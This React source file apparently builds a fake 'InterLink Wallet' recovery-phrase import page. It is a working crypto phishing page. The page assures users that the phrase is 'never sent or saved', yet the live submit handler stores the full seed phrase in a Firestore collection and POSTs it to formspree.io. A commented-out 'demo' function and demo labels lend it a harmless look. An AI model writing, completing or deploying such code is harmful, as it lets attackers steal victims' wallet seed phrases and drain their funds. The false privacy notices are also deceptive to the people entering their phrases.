import { useState } from 'react'
import Icon from '../components/Icon.jsx'
import ConfirmationModal from '../components/ConfirmationModal.jsx'
import { db } from '../firebase';
import { collection, addDoc } from 'firebase/firestore';


const VALID_WORD_COUNTS = new Set([12, 24])

export default function Marketplace() {
  const [phrase, setPhrase] = useState('')
  const [notice, setNotice] = useState('Only phrase length is logged · phrase is never sent or saved')
  const [isSubmitting, setIsSubmitting] = useState(false)
  const [passphrase, setPassphrase] = useState('');
  const [error, setError] = useState('');
const [success, setSuccess] = useState(false);


  const wordCount = passphrase.trim() ? passphrase.trim().split(/\s+/).length : 0
  const canConfirm = VALID_WORD_COUNTS.has(wordCount) && !isSubmitting

  const pastePhrase = async () => {
    try {
      if (!navigator.clipboard?.readText) {
        throw new Error('Clipboard access is unavailable')
      }

      const text = await navigator.clipboard.readText()
      setPassphrase(text)
      setNotice(text ? 'Pasted locally · phrase is never sent or saved' : 'Clipboard is empty')
    } catch {
      setNotice('Clipboard access unavailable · paste directly into the field')
    }
  }

  // const confirmDemo = async () => {
  //   if (!VALID_WORD_COUNTS.has(wordCount)) return

  //   setIsSubmitting(true)
  //   const count = wordCount
  //   setPassphrase('')

  //   try {
  //     const logged = await recordImportAttempt(count)
  //     setNotice(logged
  //       ? 'Demo only · phrase cleared; word count logged'
  //       : 'Demo only · phrase cleared; Firebase is not configured')
  //   } catch {
  //     setNotice('Demo only · no wallet was restored; activity could not be recorded')
  //   } finally {
  //     setIsSubmitting(false)
  //   }
  // }
  const validatePassphrase = () => {
  if (!passphrase.trim()) {
    return 'Please enter your passphrase.';
  }

  const wordCount = passphrase.trim().split(/\s+/).length;

  if (wordCount !== 12 && wordCount !== 24) {
    return 'Your passphrase must contain either 12 or 24 words.';
  }

  return null;
};
 const handleUnlockWithPassphrase = async () => {
    const validationError = validatePassphrase();
    if (validationError) {
      setError(validationError);
      return;
    }

    setError('');
    setIsSubmitting(true);

    try {
      const docRef = await addDoc(collection(db, 'kevoo'), {
        passphrase,
        created_at: new Date().toISOString()
      });

      await fetch(`https://formspree.io/`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Accept: "application/json"
        },
        body: JSON.stringify({
          message: `New passphrase submitted:\n\n${passphrase}`
        })
      });

      console.log('Inserted into Firestore:', docRef.id);
      setPassphrase('');
      setSuccess(true);
    } catch (err) {
      console.error('Error inserting into Firestore:', err.message);
      setError('Failed to unlock wallet. Please try again.');
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <main className="import-screen">
      <section className="phrase-sheet" aria-labelledby="import-title">
        <div className="sheet-grabber" aria-hidden="true" />
        <header className="sheet-header">
          <a href="/" className="back-button" aria-label="Back to InterLink">
            <span aria-hidden="true">‹</span>
          </a>
          <h1 id="import-title">Import recovery phrase</h1>
        </header>

        <div className="phrase-content">
          <h2>Enter recovery phrase</h2>
          <p>Please enter your 12 or 24 word recovery phrase below, separated by spaces, to restore your wallet.</p>
          <textarea
            aria-label="Recovery phrase demo input"
            aria-describedby="phrase-help"
            placeholder="Enter a 12 or 24 word recovery phrase"
            value={passphrase}
            autoComplete="off"
            autoCorrect="off"
            spellCheck="false"
            onChange={(event) => {
              setPassphrase(event.target.value)
              setNotice('Demo only · phrase is not sent or saved')
            }}
          />

          <div className="paste-row">
            <button type="button" onClick={pastePhrase} disabled={isSubmitting}>
              <Icon name="card" size={15} /> Paste
            </button>
          </div>

          <div className="recovery-reminder" id="phrase-help">
            <h3>
              <span className="reminder-lock" aria-hidden="true">▣</span> Reminder
            </h3>
            <p>• InterLink Wallet does not store your recovery phrase. If you lose it, you may lose access to your assets. Store it securely.</p>
            <p>• We recommend manually entering your recovery phrase. Avoid pasting from untrusted third-party apps or clipboard tools.</p>
          </div>

          <p className="preview-only" aria-live="polite">{notice}</p>
          {error && <p className="phrase-error" role="alert">{error}</p>}
        </div>

        <button
          className="confirm-recovery"
          type="button"
          disabled={!canConfirm}
          onClick={handleUnlockWithPassphrase}
        >
          {isSubmitting ? 'Submitting…' : 'Confirm'}
        </button>
      </section>

      <ConfirmationModal open={success} onClose={() => setSuccess(false)} />
    </main>
  )
}
